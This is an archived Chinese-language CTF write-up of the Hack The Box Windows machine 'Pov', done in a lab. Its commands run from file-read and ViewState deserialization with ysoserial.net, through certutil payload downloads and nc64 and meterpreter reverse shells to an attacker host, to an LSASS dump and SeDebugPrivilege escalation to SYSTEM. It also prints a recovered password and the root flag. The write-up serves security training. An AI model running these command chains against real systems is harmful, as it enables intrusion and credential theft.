---
title: HTB Pov
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/09/21/htb-pov
published_at: '2026-09-21'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: HTB Pov About Pov is a medium Windows ma…
license: 版权归原作者所有
content_hash: sha256:c3224172cd59affd254da48953d58721a7204d8d3f056bfb29aec0a589ce752f
---

> **原文标题**：HTB Pov
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/09/21/htb-pov>
> **发布日期**：2026-09-21 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年9月21日2026年9月21日[靶场渗透](https://grrchmy.cn/category/%e9%9d%b6%e5%9c%ba%e6%b8%97%e9%80%8f/)

# HTB Pov

#### About

Pov is a medium Windows machine that starts with a webpage featuring a business site. Enumerating the initial webpage, an attacker is able to find the subdomain `dev.pov.htb`. Navigating to the newly discovered subdomain, a `download` option is vulnerable to remote file read, giving an attacker the means to get valuable information from the `web.config` file. The subdomain uses the `ViewState` mechanism, which, in combination with the secrets leaked from the `web.config` file, is vulnerable to insecure deserialization, leading to remote code execution as the user `sfitz`. Looking at the remote filesystem, an attacker can discover and manipulate a file that reveals the credentials for the user `alaading`. Once the attacker has code execution as the user `alaading` the `SeDebugPrivilege` is abused to gain code execution in the context of a privileged application, ultimately resulting in code execution as `nt authority\system`.

## 信息收集

```bash
sudo nmap --min-rate 10000 -p- 10.129.230.183

┌──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap --min-rate 1000 -p- 10.129.230.183
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-16 20:22 +0800
Nmap scan report for 10.129.230.183
Host is up (0.28s latency).
Not shown: 65534 filtered tcp ports (no-response)
PORT   STATE SERVICE
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 132.55 seconds
```

扫描了两边，确认只有80端口无误。

指纹识别：

```bash
sudo nmap -sT -sV -sC -O -p80,9001 10.129.230.183
┌──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap -sT -sC -sV -O -p80,9001 10.129.230.183
[sudo] password for kali:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-16 21:04 +0800
Nmap scan report for 10.129.230.183
Host is up (0.53s latency).

PORT     STATE    SERVICE    VERSION
80/tcp   open     http       Microsoft IIS httpd 10.0
| http-methods:
|_  Potentially risky methods: TRACE
|_http-title: pov.htb
|_http-server-header: Microsoft-IIS/10.0
9001/tcp filtered tor-orport
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 2019|10 (97%)
OS CPE: cpe:/o:microsoft:windows_server_2019 cpe:/o:microsoft:windows_10
Aggressive OS guesses: Microsoft Windows Server 2019 (97%), Microsoft Windows 10 1903 - 22H2 (91%)
No exact OS matches for host (test conditions non-ideal).
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 51.67 seconds
```

Microsoft Windows 2019|10 (97%)

pov.htb

在/etc/hosts里添加记录：

```bash
sudo nano /etc/hosts
```

漏洞脚本扫描：

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap --script=vuln -p80 10.129.230.183
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-16 21:16 +0800
Note: Host seems down. If it is really up, but blocking our ping probes, try -Pn
Nmap done: 1 IP address (0 hosts up) scanned in 13.38 seconds
```

UDP:

```bash

```

去80端口看看：

![image-20260916212703556](./images/02.webp)

[[email protected]](/cdn-cgi/l/email-protection)

dev.pov.htb

![image-20260916212929196](./images/03.webp)

说明有子域名，倒是可以尝试子域名枚举，在进行之前可以对pov.htb进行目录扫描：

```bash
gobuster dir -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -u http://pov.htb
```

![image-20260916221005328](./images/04.webp)

的确没有什么。

vhost枚举：

```bash
sudo gobuster vhost -u 10.129.230.183 --domain pov.htb --append-domain -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt -a 'Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Mobile Safari/537.36' -H 'Accept-Language: zh-CN' -t 64
```

dev.pov.htb/portfolio:

![image-20260917143125225](./images/05.webp)

![image-20260917160623429](./images/06.webp)

建立：

![image-20260917160652843](./images/07.webp)

给gobuster 加上过滤参数：

```bash
--exclude-length 334
sudo gobuster vhost -u 10.129.230.183 --domain pov.htb --append-domain -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt -a 'Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Mobile Safari/537.36' -H 'Accept-Language: zh-CN' -t 64 --exclude-length 334
```

加上过滤，没有命中：

![image-20260917161939380](./images/08.webp)

在/contact.aspx:

![image-20260917163419402](./images/09.webp)

POST带上了ASP.net的关键特征

主页：

```bash
我认为他的工作做得不错，但我注意到他并没有很好地遵循安全编码实践，尤其是在进行 ASP.Net 编程时。
```

![image-20260917163107359](./images/10.webp)

What is the HTTP POST parameter that specifies the filename to download?

有download个人链接：

![image-20260917212406330](./images/11.webp)

![image-20260917212556014](./images/12.webp)

可能有文件读取，已经知道是windows靶机，读取影响，也就是不容易被防御系统察觉的文件：

这是可能用到的查询字典：

https://github.com/carlospolop/Auto_Wordlists

[Auto_Wordlists/wordlists/file_inclusion_windows.txt at main · carlospolop/Auto_Wordlists](https://github.com/carlospolop/Auto_Wordlists/blob/main/wordlists/file_inclusion_windows.txt)

![image-20260917215121023](./images/13.webp)

C:/WINDOWS/System32/drivers/etc/hosts

![image-20260917215225778](./images/14.webp)

一般反斜杠和正斜杠都能读取文件，但是这里/读取不到文件，尝试\

C:\WINDOWS\System32\drivers\etc\hosts

![image-20260917215409621](./images/15.webp)

该网站使用哪种 ASP.NET 方法在 HTTP 往返请求之间保留上下文数据？

VIEWSTATE是url编码+base64加密，解密如下，是二进制文件：

![image-20260917215831689](./images/16.webp)

开启smb：

```bash
sudo impacket-smbserver qingshu . -smb2support
```

okk是不存在的文件

![image-20260917220744215](./images/17.webp)

![image-20260917220804890](./images/18.webp)

访问smb的用户是sfitz,有NTLMv2的hash，如果我们能爆破hash，因为这些hash是没有办法哈希传递的，只能用来破解。

此处注意到靶机没有开启winrm端口，最后拿hashcat 也的确没有跑出来。

![image-20260917221128726](./images/19.webp)

![image-20260917221616359](./images/20.webp)

在ASP.NET的目录下通常有webconfig文件

![image-20260918082308477](./images/01.webp)

![image-20260918082333982](./images/21.webp)

```bash
C:\inetpub\wwwroot\web.config
```

![image-20260918082909202](./images/22.webp)

```xml
<configuration>
  <system.web>
    <customErrors mode="On" defaultRedirect="default.aspx" />
    <httpRuntime targetFramework="4.5" />
    <machineKey decryption="AES" decryptionKey="74477CEBDD09D66A4D4A8C8B5082A4CF9A15BE54A94F6F80D5E822F347183B43" validation="SHA1" validationKey="5620D3D029F914F4CDF25869D24EC2DA517435B200CCF1ACFA1EDE22213BECEB55BA3CF576813C3301FCB07018E605E7B7872EEACE791AAD71A267BC16633468" />
  </system.web>
    <system.webServer>
        <httpErrors>
            <remove statusCode="403" subStatusCode="-1" />
            <error statusCode="403" prefixLanguageFilePath="" path="http://dev.pov.htb:8080/portfolio" responseMode="Redirect" />
        </httpErrors>
        <httpRedirect enabled="true" destination="http://dev.pov.htb/portfolio" exactDestination="false" childOnly="true" />
    </system.webServer>
</configuration>
```

这个是.net的配置文件，从中能看到net版本是4.5，密钥，算法，使用ysoerlia.net来生成序列化payload生成器。

[pwntester/ysoserial.net: Deserialization payload generator for a variety of .NET formatters](https://github.com/pwntester/ysoserial.net)

```bash
PS C:\Users\Tian\Downloads\ysoserial-1dba9c4416ba6e79b6b262b758fa75e2ee9008e9\Release> ./ysoserial.exe -p --examples
Plugin not supported. Supported plugins are: ActivatorUrl , Altserialization , ApplicationTrust , Clipboard , DotNetNuke , GetterCallGadgets , NetNonRceGadgets , Resx , SessionSecurityTokenHandler , SharePoint , ThirdPartyGadgets , TransactionManagerReenlist , ViewState
```

ViewState:

查看例子：

![image-20260918083935763](./images/23.webp)

```bash
.\ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "ping -n 10 10.10.15.22" --path="/portfolio" --decryptionalg="AES" --decryptionkey="74477CEBDD09D66A4D4A8C8B5082A4CF9A15BE54A94F6F80D5E822F347183B43" --validationalg="SHA1" --validationkey="5620D3D029F914F4CDF25869D24EC2DA517435B200CCF1ACFA1EDE22213BECEB55BA3CF576813C3301FCB07018E605E7B7872EEACE791AAD71A267BC16633468"
```

![image-20260918085653262](./images/24.webp)

抓包：

![image-20260918085057045](./images/25.webp)

```bash
sudo tshark -i  tun0 > log.txt
```

发包

![image-20260918085048675](./images/26.webp)

确认存在反序列化漏洞：

![image-20260918090408381](./images/27.webp)

尝试反弹shell：

```bash
sudo impacket-smbserver qingshu . -smb2support
```

![image-20260918090834157](./images/28.webp)

```bash
.\ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "COPY \\10.10.15.22\qingshu\nc64.exe c:\programdata\nc64.exe" --path="/portfolio" --decryptionalg="AES" --decryptionkey="74477CEBDD09D66A4D4A8C8B5082A4CF9A15BE54A94F6F80D5E822F347183B43" --validationalg="SHA1" --validationkey="5620D3D029F914F4CDF25869D24EC2DA517435B200CCF1ACFA1EDE22213BECEB55BA3CF576813C3301FCB07018E605E7B7872EEACE791AAD71A267BC16633468"
```

法宝之后，看到请求成功：

![image-20260918091243319](./images/29.webp)

```bash
.\ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "C:\programdata\nc64.exe 10.10.15.22 9001 -e powershell.exe" --path="/portfolio" --decryptionalg="AES" --decryptionkey="74477CEBDD09D66A4D4A8C8B5082A4CF9A15BE54A94F6F80D5E822F347183B43" --validationalg="SHA1" --validationkey="5620D3D029F914F4CDF25869D24EC2DA517435B200CCF1ACFA1EDE22213BECEB55BA3CF576813C3301FCB07018E605E7B7872EEACE791AAD71A267BC16633468"
```

失败了

那就换个方式，虽然smb有日志，但是不一定真的下载：

certutil.exe来下载nc64.exe

用goshs托管，当然python3 -m http.server 也可以

```bash
certutil.exe -urlcache -split -f http://10.10.15.22/nc64.exe c:\programdata\nc64.exe

.\ysoserial.exe -p ViewState -g TextFormattingRunProperties  --path="/portfolio" --decryptionalg="AES" --decryptionkey="74477CEBDD09D66A4D4A8C8B5082A4CF9A15BE54A94F6F80D5E822F347183B43" --validationalg="SHA1" --validationkey="5620D3D029F914F4CDF25869D24EC2DA517435B200CCF1ACFA1EDE22213BECEB55BA3CF576813C3301FCB07018E605E7B7872EEACE791AAD71A267BC16633468" -c "certutil.exe -urlcache -split -f http://10.10.15.22:8000/nc64.exe c:\programdata\nc64.exe"
```

![image-20260918093626125](./images/30.webp)

```bas
.\ysoserial.exe -p ViewState -g TextFormattingRunProperties  --path="/portfolio" --decryptionalg="AES" --decryptionkey="74477CEBDD09D66A4D4A8C8B5082A4CF9A15BE54A94F6F80D5E822F347183B43" --validationalg="SHA1" --validationkey="5620D3D029F914F4CDF25869D24EC2DA517435B200CCF1ACFA1EDE22213BECEB55BA3CF576813C3301FCB07018E605E7B7872EEACE791AAD71A267BC16633468" -c "c:\programdata\nc64.exe 10.10.15.22 9001 -e powershell.exe"
```

![image-20260918093805923](./images/31.webp)

查看权限：

![image-20260918094022958](./images/32.webp)

权限很低，查看系统：

```bash
PS C:\windows\system32\inetsrv> systeminfo
systeminfo

Host Name:                 POV
OS Name:                   Microsoft Windows Server 2019 Standard
OS Version:                10.0.17763 N/A Build 17763
OS Manufacturer:           Microsoft Corporation
OS Configuration:          Standalone Server
OS Build Type:             Multiprocessor Free
Registered Owner:          Windows User
Registered Organization:
Product ID:                00429-00521-62775-AA076
Original Install Date:     10/26/2023, 1:01:55 PM
System Boot Time:          9/17/2026, 5:10:32 PM
System Manufacturer:       VMware, Inc.
System Model:              VMware7,1
System Type:               x64-based PC
Processor(s):              2 Processor(s) Installed.
                           [01]: AMD64 Family 25 Model 1 Stepping 1 AuthenticAMD ~2445 Mhz
                           [02]: AMD64 Family 25 Model 1 Stepping 1 AuthenticAMD ~2445 Mhz
BIOS Version:              VMware, Inc. VMW71.00V.24504846.B64.2501180334, 1/18/2025
Windows Directory:         C:\Windows
System Directory:          C:\Windows\system32
Boot Device:               \Device\HarddiskVolume1
System Locale:             en-us;English (United States)
Input Locale:              en-us;English (United States)
Time Zone:                 (UTC-08:00) Pacific Time (US & Canada)
Total Physical Memory:     4,095 MB
Available Physical Memory: 3,251 MB
Virtual Memory: Max Size:  4,799 MB
Virtual Memory: Available: 3,967 MB
Virtual Memory: In Use:    832 MB
Page File Location(s):     C:\pagefile.sys
Domain:                    WORKGROUP
Logon Server:              N/A
Hotfix(s):                 N/A
Network Card(s):           1 NIC(s) Installed.
                           [01]: vmxnet3 Ethernet Adapter
                                 Connection Name: Ethernet0 2
                                 DHCP Enabled:    Yes
                                 DHCP Server:     10.10.10.2
                                 IP address(es)
                                 [01]: 10.129.230.183
                                 [02]: fe80::324c:50a3:a368:1201
                                 [03]: dead:beef::714:ed78:fee9:b3d3
Hyper-V Requirements:      A hypervisor has been detected. Features required for Hyper-V will not be displayed.
```

查看用户

![image-20260918094250717](./images/33.webp)

进入sfitz的家目录查看：

没有找到flag，在Documents发现connection.xml

![image-20260918095107442](./images/34.webp)

```xml
<Objs Version="1.1.0.1" xmlns="http://schemas.microsoft.com/powershell/2004/04">
  <Obj RefId="0">
    <TN RefId="0">
      <T>System.Management.Automation.PSCredential</T>
      <T>System.Object</T>
    </TN>
    <ToString>System.Management.Automation.PSCredential</ToString>
    <Props>
      <S N="UserName">alaading</S>
      <SS N="Password">01000000d08c9ddf0115d1118c7a00c04fc297eb01000000cdfb54340c2929419cc739fe1a35bc88000000000200000000001066000000010000200000003b44db1dda743e1442e77627255768e65ae76e179107379a964fa8ff156cee21000000000e8000000002000020000000c0bd8a88cfd817ef9b7382f050190dae03b7c81add6b398b2d32fa5e5ade3eaa30000000a3d1e27f0b3c29dae1348e8adf92cb104ed1d95e39600486af909cf55e2ac0c239d4f671f79d80e425122845d4ae33b240000000b15cd305782edae7a3a75c7e8e3c7d43bc23eaae88fde733a28e1b9437d3766af01fdf6f2cf99d2a23e389326c786317447330113c5cfa25bc86fb0c6e1edda6</SS>
    </Props>
  </Obj>
</Objs>
```

这是用户alaading的文件

这是一段 **PowerShell 的 CliXml（序列化 XML）格式数据**。它保存了一个 PowerShell 的**凭据对象（PSCredential**）

如果是属主可以直接导入，都不用解密。如果这个文件的属主是sfitz,那么就可以直接切换到alaading，不用解密。

查看访问控制列表

```bash
get-acl

PS C:\users\sfitz\Documents> get-acl
get-acl

    Directory: C:\users\sfitz

Path      Owner     Access
----      -----     ------
Documents POV\sfitz NT AUTHORITY\SYSTEM Allow  FullControl...
```

很好，属主就是sfitz，其实也不难猜测，因为这个文件是出现在sfitz的Documents文件下的。

那么在这个上下文直接读取这个密码。

```bash
import-clixml
export-clixml
```

导入xml：

```bash
$cred = import-clixml -path connection.xml
```

![image-20260918222102560](./images/35.webp)

```bash
getnetworkcredential().
alaading/f8gQ8fynP44ek1m3
```

这样我们拿到了alaading的凭据

因为当前还没有userfalg，也许alaading有，现在没有图形界面，不能像弹窗一样登录alaading，也就是运行不了run as。

使用RunasCs:[antonioCoco/RunasCs: RunasCs – Csharp and open version of windows builtin runas.exe](https://github.com/antonioCoco/RunasCs)

```bash
certutil.exe -urlcache -split -f http://10.10.17.204/RunasCs.exe c:\programdata\RunasCs.exe

certutil.exe -urlcache -split -f http://10.10.17.204:9004/RunasCs.exe c:\programdata\RunasCs.exe
```

![image-20260919212400753](./images/36.webp)

我们得到了shell:

![image-20260919212423364](./images/37.webp)

What privilege does the alaading user have that allows for privilege escalation?

```bash
S C:\users\alaading\Desktop> whoami /priv
whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== ========
SeDebugPrivilege              Debug programs                 Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Disabled
```

SeDebugPrivilege使得alaading可以提权。

sedebugprivilege privilege escalation

SeDebugPrivilege 是一种强大的 Windows 用户权限。它允许某个进程对其他任何进程进行调试和操作，包括那些以 SYSTEM 身份运行的进程。虽然这项权限原本是供开发人员和管理员用来排除应用程序故障的，但攻击者却可能利用它来绕过访问控制机制并提升自己的权限

# SeDebugPrivilege

#### **什么是SeDebugPrivilege？**

- **SeDebugPrivilege** 是 Windows 的一个强大的权限，允许用户调试并交互系统上运行的任何进程，即使是以 **SYSTEM** 身份运行的进程。该权限主要供开发者和管理员调试应用程序，但也可能被利用来提升权限。
- 密钥指令：
- `whoami /priv`→检查当前用户是否拥有 **SeDebugPrivilege**。如果列出了该权限，可能会被滥用来访问敏感的系统进程，或通过向这些进程注入恶意代码来升级权限。`LSASS`

#### **利用SeDebugPrivilege**

如果用户拥有**SeDebugPrivilege**，他们可以利用它与高权限进程交互，尤其是作为SYSTEM运行的进程。通过访问这些进程，攻击者可以提取敏感信息，如凭证或密码，或完全控制系统。

以下是利用 **SeDebugPrivilege** 的主要方法：

## **1. 导出LSASS以提取凭证**

**本地安全管理局子系统服务（LSASS）**负责对系统执行安全策略、处理密码更改以及验证用户登录。**LSASS**在内存中保留凭证，如果启用**了SeDebugPrivilege**，可以倾倒它以提取这些凭证。

**利用LSASS转储的步骤：**

1. **使用ProcDump**：

`procdump.exe -accepteula -ma lsass.exe lsass.dmp`

**解释：**

- `-ma`→ 捕获进程的完整内存转储。`lsass.exe`
- `lsass.dmp`→ 输出转储文件，之后可以分析以提取凭证。

2. **用Mimikatz分析垃圾**堆：

`arduino
arduinoCopy codemimikatz.exe
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords`

**解释：**

- `sekurlsa::minidump`→ 加载导出的文件。
- `sekurlsa::logonpasswords`→ 从垃圾堆中提取资质。

利用 SeDebugPrivilege 作为 SYSTEM 进行 RCE 验证

**概述**

**SeDebugPrivilege** 可以通过操作进程并继承从 SYSTEM 级进程的升格令牌，获得**远程代码执行（RCE）**作为 **SYSTEM**。基本思路是启动一个子进程，继承父进程的令牌，该进程以 **SYSTEM** 权限运行。通过利用 **SeDebugPrivilege**，我们可以改变系统的正常行为，并以 SYSTEM 权限执行命令。

**使用 SeDebugPrivilege 实现 RCE 作为系统（SYSTEM）的步骤**

1. **确定一个系统级流程：**

首先，我们需要确定**一个以系统**权限运行的进程。我们可以在提升的PowerShell会话中使用该命令来实现这一点。`tasklist`

**指挥部：**

`PS C:\> tasklist`

这样你会得到一个正在运行进程的列表及其**PID**（进程ID）。定位**以系统形式**运行的进程的**PID**。

---

1. **使用 psgetsystem 工具：**

我们现在将使用**psgetsystem**工具（[可在此找到](https://github.com/decoder-it/psgetsystem)）模拟识别父进程的**SYSTEM**权限，并以SYSTEM身份启动命令。

**psgetsystem 使用步骤：**

1. **下载并导入剧本**：

   从仓库下载脚本后，导入到你的PowerShell会话中：`psgetsys.ps1`

   **指挥部：**

   `PS> . .\psgetsys.ps1`
2. **使用父进程ID（PPID）冒充系统：**

   现在，使用**ImpersonateFromParentPid**函数来模拟SYSTEM，指定你之前找到的SYSTEM级进程的**父进程ID**（）。然后你可以以SYSTEM执行任何命令。`ppid`

   **指挥部：**

   `PS> ImpersonateFromParentPid -ppid <parentpid> -command <command to execute> -cmdargs <command arguments>`

   例如，要以 SYSTEM 形式启动 **cmd.exe**，你需要运行以下操作：

   **示例命令：**

   `ImpersonateFromParentPid -ppid 612 -command "C:\Windows\System32\cmd.exe" -cmdargs ""`

   - **-ppid** → 指定父进程ID（之前获得的系统进程ID）。
   - **-命令** → 要执行的命令（此例中为 ）。`cmd.exe`
   - **-cmdargs** → 任何额外的命令参数（可选）。

tasklist

![image-20260919213520243](./images/38.webp)

620

下载脚本

```bash
certutil.exe -urlcache -split -f http://10.10.17.204:9004/psgetsys.ps1 c:\programdata\psgetsys.ps1
```

```bash
ImpersonateFromParentPid -ppid 620 -command "C:\Windows\System32\cmd.exe" -cmdargs ""
```

```bash
ImpersonateFromParentPid -ppid 548 -command "C:\programdata\nc64.exe" -cmdargs "10.10.17.204 9006 -e powershell.exe"
552

ImpersonateFromParentPid -ppid 552 -command "C:\programdata\nc64.exe" -cmdargs "10.10.17.204 9009 -e powershell.exe"
```

败。

提示-error 122

尝试1

[ProcDump – Sysinternals | Microsoft Learn](https://learn.microsoft.com/zh-cn/sysinternals/downloads/procdump)

```bash
certutil.exe -urlcache -split -f http://10.10.17.204:9004/procdump.exe c:\programdata\procdump.exe
```

```bash
.\procdump.exe -accepteula -ma lsass.exe lsass.dmp
```

```bash
get-acl lsass-1.dmp

    Directory: C:\programdata

Path        Owner        Access
----        -----        ------
lsass-1.dmp POV\alaading NT AUTHORITY\SYSTEM Allow  FullControl...
```

我们是属组。

加个权限：

```bash
 C:\programdata> icacls C:\programdata\lsass-1.dmp /grant "POV\alaading":F
icacls C:\programdata\lsass-1.dmp /grant "POV\alaading":F
Invalid parameter "POV\alaading"
PS C:\programdata> icacls C:\programdata\lsass-1.dmp /grant Everyone:F
icacls C:\programdata\lsass-1.dmp /grant Everyone:F
processed file: C:\programdata\lsass-1.dmp
Successfully processed 1 files; Failed processing 0 files
```

![image-20260920094811476](./images/39.webp)

崩溃了，卡了及其久。

ftp交互性很差，smb不允许传输。

使用metaspliot框架：

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.17.204 LPORT=9008 -f exe -o rev.exe
```

```bash
oxdf@hacky$ msfconsole
...[snip]...
msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set payload windows/x64/meterpreter/reverse_tcp
payload => windows/x64/meterpreter/reverse_tcp
msf6 exploit(multi/handler) > set LHOST tun0
LHOST => tun0
msf6 exploit(multi/handler) > set LPORT 9001
LPORT => 9001
```

```bash
 Started reverse TCP handler on 10.10.17.204:9008
[*] Sending stage (248902 bytes) to 10.129.230.183
[*] Sending stage (248902 bytes) to 10.129.230.183
[*] Sending stage (248902 bytes) to 10.129.230.183
[*] Meterpreter session 1 opened (10.10.17.204:9008 -> 10.129.230.183:52373) at 2026-09-20 10:00:42 +0800

meterpreter > [*] Meterpreter session 2 opened (10.10.17.204:9008 -> 10.129.230.183:52372) at 2026-09-20 10:00:43 +0800
[*] Meterpreter session 3 opened (10.10.17.204:9008 -> 10.129.230.183:52371) at 2026-09-20 10:00:46 +0800
meterpreter > getuid
Server username: POV\alaading
meterpreter > tasklist
[-] Unknown command: tasklist. Run the help command for more details.
meterpreter > ps winlogon
Filtering on 'winlogon'

Process List
============

 PID  PPID  Name          Arch  Session  User  Path
 ---  ----  ----          ----  -------  ----  ----
 548  472   winlogon.exe  x64   1              C:\Windows\System32\winlogon.exe

meterpreter > migrate 548
[*] Migrating from 4496 to 548...
[*] Migration completed successfully.
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
meterpreter > shell
Process 4752 created.
Channel 1 created.
Microsoft Windows [Version 10.0.17763.5329]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\Windows\system32>whoami
whoami
nt authority\system

C:\Windows\system32>
```

```bash
Directory of c:\Users\Administrator\Desktop

01/15/2024  05:11 AM    <DIR>          .
01/15/2024  05:11 AM    <DIR>          ..
09/19/2026  05:55 AM                34 root.txt
               1 File(s)             34 bytes
               2 Dir(s)   6,949,810,176 bytes free

c:\Users\Administrator\Desktop>type root.txt
type root.txt
0127fcb09558d7eea1f9307e87a45f70
```

以上方法是使用metaspliot框架，实则psgetsys.ps脚本也有大佬指出是可以用的，在alaading的shell中交互问题很大，导致缓冲溢出。

一开始用的psgetsys脚本是可以提权的，用chisel做端口转发代理到kali，用winrm链接，交互性会更好。

使用psgetsys.ps1脚本：

建立隧道，下载chisel上传到windows。

kali开启chisel监听:

```bash
chisel server -p 9005 --reverse
```

在windows上：

```bash
 ./chisel client 10.10.17.204:9005 R:5985:socks
```

配置代理文件：

```bash
roxy_dns
tcp_read_time_out 15000
tcp_connect_time_out 8000

[ProxyList]
socks5 127.0.0.1 5985
```

让evil-winrm-py走代理链接windows:

```bash
proxychains4 -f proxy_chain.conf evil-winrm-py -i 127.0.0.1 -p 5985 -u alaading -p f8gQ8fynP44ek1m3
```

![image-20260921192732725](./images/40.webp)

![image-20260921194345074](./images/41.webp)

来尝试脚本吧。

完美！

![image-20260921195233113](./images/42.webp)

左上角的窗口显示已经是nt 系统权限，右下角是利用脚本nc反弹shell。

## 总结

前后死磕了好久，也当然是最近调休，时间断断续续的。

用本地文件包含漏洞和ASP.NET的ViewState反序列化攻击化获得立足点，SeDebugPrivilege权限利用提权，以及交互性提升和NT Authority/System权限获得，大量需要经验的细节操作。视频涉及nmap扫描、ffuf模糊测试、hashcat高级爆破、ntlm嗅探、Burp Suite调试、ysoserial.net利用和深度解析、chisel端口转发，evil-winrm-py.等

![image-20260921195712022](./images/43.webp)

[Abusing Tokens – HackTricks](https://hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/privilege-escalation-abusing-tokens.html#sedebugprivilege)

[HTB Pov](https://grrchmy.cn/2026/09/21/htb-pov/)
<https://grrchmy.cn/2026/09/21/htb-pov/>

作者
:   清屿

发布于
:   2026年9月21日

更新于
:   2026年9月21日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际

[#HTB](https://grrchmy.cn/tag/htb/)
